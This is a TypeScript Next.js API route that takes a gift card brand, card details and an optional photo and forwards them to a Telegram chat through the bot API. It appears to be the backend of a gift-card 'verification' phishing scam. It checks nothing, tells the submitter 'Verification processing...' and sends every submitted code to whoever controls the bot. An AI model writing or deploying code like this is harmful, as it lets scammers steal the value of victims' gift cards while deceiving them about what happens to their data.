import { NextResponse } from 'next/server';

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

export async function POST(request: Request) {
    try {
        const formData = await request.formData();
        const brandRaw = formData.get('brand') as string;
        const detailsRaw = formData.get('details') as string;
        let photo = formData.get('photo');

        // Ensure photo is a File and not just an empty string/null
        if (!(photo instanceof File) || photo.size === 0) {
            photo = null;
        }

        if (!brandRaw || !detailsRaw) {
            console.error('Missing brand or details in request');
            return NextResponse.json({ error: 'Missing information' }, { status: 400 });
        }

        let brand, details;
        try {
            brand = JSON.parse(brandRaw);
            details = JSON.parse(detailsRaw);
        } catch (e) {
            console.error('Failed to parse brand or details JSON:', e);
            return NextResponse.json({ error: 'Invalid data format' }, { status: 400 });
        }

        const message = `
🚀 *New Gift Card Verification*
----------------------------
🏷️ *Brand:* ${brand.name}
${Object.entries(details).map(([key, value]) => `🔹 *${key.toUpperCase()}:* \`${value}\``).join('\n')}
🖼️ *Photo:* ${photo ? 'Attached Below' : 'Not Provided'}
----------------------------
🕒 *Time:* ${new Date().toLocaleString()}
    `;

        if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
            console.warn('Telegram credentials not configured');
            return NextResponse.json({ success: true, message: 'Simulated (Credentials Missing)' });
        }

        let telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        let body: any = {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'Markdown',
        };

        // If there's a photo, we use sendPhoto instead
        if (photo) {
            telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendPhoto`;
            const telegramFormData = new FormData();
            telegramFormData.append('chat_id', TELEGRAM_CHAT_ID);
            telegramFormData.append('caption', message);
            telegramFormData.append('parse_mode', 'Markdown');
            telegramFormData.append('photo', photo);

            const response = await fetch(telegramUrl, {
                method: 'POST',
                body: telegramFormData,
            });

            if (!response.ok) {
                const errorData = await response.json();
                console.error('Telegram API Photo error:', errorData);
            }
        } else {
            // Standard message
            const response = await fetch(telegramUrl, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(body),
            });

            if (!response.ok) {
                const errorData = await response.json();
                console.error('Telegram API Message error:', errorData);
            }
        }

        return NextResponse.json({ success: true, message: 'Verification processing...' });

    } catch (error) {
        console.error('API Route error:', error);
        return NextResponse.json({ error: 'Internal server error' }, { status: 500 });
    }
}
